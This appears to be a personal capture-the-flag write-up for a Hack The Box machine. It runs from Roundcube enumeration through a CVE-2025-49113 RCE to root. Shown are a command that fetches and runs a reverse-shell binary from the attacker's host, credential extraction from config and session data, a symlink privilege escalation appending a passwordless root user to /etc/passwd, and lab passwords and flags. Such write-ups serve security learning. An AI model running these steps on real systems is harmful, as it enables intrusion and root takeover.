# Enumeration

| Property              | Value                 |
| --------------------- | --------------------- |
| IP                    | 10.129.x.x            |
| OS family             | Linux                 |
| Ports                 | 22,80                 |
| Domain                |                       |
| Hostname              |                       |
| Web server            | nginx 1.24.0 (Ubuntu) |
| Web server language   | PHP 8.3               |
| Web server frameworks |                       |

## Foothold
Initial enumeration
- Interesting ports: SSH, HTTP
- Start with creds `tyler:LhKL1o9Nm3X2`

HTTP
- Redirects to mail.outbound.htb -> add to /etc/hosts
- Roundcube Webmail
	- Has many vulnerabilities, want to find out version
	- Seems to be a PHP app, so the web server is probably also in PHP
	- https://github.com/roundcube/roundcubemail -> plugin support
- `feroxbuster` (no auth) -> mostly got 403
	- http://mail.outbound.htb/plugins
	- http://mail.outbound.htb/plugins/archive
	- http://mail.outbound.htb/skins
- `feroxbuster` (auth)
- Website has some interesting JS on an `rcmail` object
- Login is on http://mail.outbound.htb/?_task=login -> maybe another object for `feroxbuster`
- HTML says `rcversion":10610`, which seems like 1.06.10 or 1.0.610, or maybe just 1.0.6
- Public exploits
	- Should be more than enough available
- Log in as `tyler:LhKL1o9Nm3X2`
	- Not much interesting except for the "Settings" tab
	- Version = 1.6.10
	- Installed plugins
		- archive 3.5
		- filesystem_attachments 1.0
		- jqueryui 1.13.2
		- zipdownload 3.4
- Post-auth RCE exploit
	- [Offsec exploit description](https://www.offsec.com/blog/cve-2025-49113/)
	- [Fearsoff exploit description](https://fearsoff.org/research/roundcube)
	- Exploit script by Fearsoff: https://github.com/fearsoff-org/CVE-2025-49113

Logged in as `www-data`
- Roundcube dir: `/var/www/html/roundcube/public_html`
- Machine doesn't have `sudo`?
- PHP version 8.3
- Local IMAP server is Dovecot (with user `docevot`)
	- `dovecot --version` says it's Dovecot 2.3.21 -> no public exploit
- /var/www/html/roundcube/config/config.inc.php has DB creds: `mysql://roundcube:RCDBPass2025@localhost/roundcube` -> seems like user = roundcube, database = roundcube -> try `mysql -u roundcube -p RCDBPass2025 roundcube` -> mess around and find that `mysql --user=roundcube --password=RCDBPass2025 -D roundcube` works
	- `mysql Ver 15.1 Distrib 10.11.13-MariaDB`
	- See https://hackviser.com/tactics/pentesting/services/mysql
	- TODO: Check database again for more info and try to crack a user password
	- Found session IDs -> tried them, but might have to also reverse `roundcube_sessauth` to activate them -> `$vars` contains data, but not sure what -> can decode the `vars` data with `base64 -d` -> contains jacob's password: `L7Rv00A8TuwJAr67kITxxcSgnIk25Am/`
	- Active plugins: `zipdownload` and `archive`
	- `$config['des_key'] = 'rcmail-!24ByteDESkey*Str';` -> used to encrypt the user's IMAP password which is stored in the session record.
	- Can use `bin/decrypt.sh 'L7Rv00A8TuwJAr67kITxxcSgnIk25Am/'` on the server to get Jacob's password: `595mO8DmwGeD`

Logged into Roundcube Webmail as jacob
- "Resource monitoring enabled with Below" and Jacob has permission to view the logs
- Got another password: `gY4Wr3a1evp4`


Commands
```bash
nmap -T4 -sS -p- -sC -sV -oN nmap.txt $ip
curl -I $ip
gobuster dns -d outbound.htb -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt
feroxbuster --url http://10.10.10.146/uploads --wordlist /usr/share/seclists/Discovery/Web-Content/raft-small-words.txt -x php,js
sspl Roundcube Webmail && sspl Roundcube

# Shell as www-data
php CVE-2025-49113.php http://mail.outbound.htb tyler LhKL1o9Nm3X2 '/tmp/revy.elf'
mysql --user=roundcube --password=RCDBPass2025 -D roundcube
show databases;
use $db_name;
show tables;
show columns from $table_name;
select * from session;
quit
bin/decrypt.sh 'L7Rv00A8TuwJAr67kITxxcSgnIk25Am/'  # 595mO8DmwGeD

ssh jacob@$ip
```
## Privilege escalation

| Property       | Value                        |
| -------------- | ---------------------------- |
| Internal ports | 3306, 110, 143, 25, 995, 993 |
| Processes      |                              |
| Architecture   | x86_64                       |
| Kernel version | 6.8.0-63-generic             |
| OS name        | Ubuntu 24.04.2 LTS           |
| Mounts         |                              |
| Hostname       | mail.outbound.htb            |
Logged in as `jacob`
- `sudo -l`: can run `below` as `sudo` -> (Facebook) Below is a resource monitoring tool
- Googling "Below resource monitoring exploit" finds an exploit: https://sploitus.com/exploit?id=B09EE953-7AA3-5268-8B76-7694E59E45F6&utm_source=rss&utm_medium=rss
- `below` appears to be vulnerable to CVE-2025-27591 -> public exploits look a bit incomplete, so I should create my own
	- Read about the symlink attack: https://www.openwall.com/lists/oss-security/2025/03/12/1
	- Dir `/var/log/below/error_root.log` is world-writeable, so we can remove it and instead create a symlink from `/var/log/below/error_root.log` to `/etc/passwd`
		- `below` will then run as root and set `666` permissions on the symlinked file, after which we can edit it ourselves

Commands
```bash
rm /var/log/below/error_root.log && ln -s /etc/passwd /var/log/below/error_root.log && sudo /usr/bin/below record
echo 'duncan::0:0:root:/root:/bin/bash' >> /etc/passwd
```
# Data
Users

| Username  | Password                   | Hash | Email | Comments                                                                                             |
| --------- | -------------------------- | ---- | ----- | ---------------------------------------------------------------------------------------------------- |
| tyler     | `LhKL1o9Nm3X2`             |      |       |                                                                                                      |
| jacob     | `595mO8DmwGeD`             |      |       | Encrypted password = `L7Rv00A8TuwJAr67kITxxcSgnIk25Am/`<br><br>SSH/machine password = `gY4Wr3a1evp4` |
| mel       |                            |      |       |                                                                                                      |
| roundcube | `RCDBPass2025`             |      |       |                                                                                                      |
|           | `rcmail-!24ByteDESkey*Str` |      |       |                                                                                                      |

Database tables for database `roundcube`

| Table | Columns |
| ----- | ------- |
| users |         |

Jacob info from decoded session info
- Auth secret: `DpYqv6maI9HxDL5GhcCd8JaQQW`
- Password: `L7Rv00A8TuwJAr67kITxxcSgnIk25Am/`
- Request token: `TIsOaABA1zHSXZOBpH6up5XFyayNRHaw`
- Decoding/decrypting the data
	- Password is encrypted in program/include/rcmail.php
		- Actual function is `encrypt(clear, des_key)` in rcube.php -> should try to run `decrypt` with tyler's password and the DES key -> pw = `6PUjjgCQVmbzSrFMacxAH9EaZbUw5o1m` and key= `rcmail-!24ByteDESkey*Str`
	- `session_auth` is defined in `$config['session_auth_name']` -> auth_secret is just a random string 
# Exploitation commands
```bash
php CVE-2025-49113.php http://mail.outbound.htb tyler LhKL1o9Nm3X2 'wget http://10.10.14.47/revy.elf -O /tmp/revy.elf; chmod +x /tmp/revy.elf; /tmp/revy.elf'
mysql --user=roundcube --password=RCDBPass2025 -D roundcube
bin/decrypt.sh 'L7Rv00A8TuwJAr67kITxxcSgnIk25Am/'

ssh jacob@$ip  # 595mO8DmwGeD
rm /var/log/below/error_root.log && ln -s /etc/passwd /var/log/below/error_root.log && sudo /usr/bin/below record
echo 'duncan::0:0:root:/root:/bin/bash' >> /etc/passwd
su duncan
```

# Flags

| user.txt | e5d7db2fe0db70388f2b1a0a2c9b7c1c |
| -------- | -------------------------------- |
| root.txt | 3c238b8698faaf1ef6893ec61f883efb |
# Lessons learned
Misc
- `mysql` database enum -> TODO: document commands for `mysql`
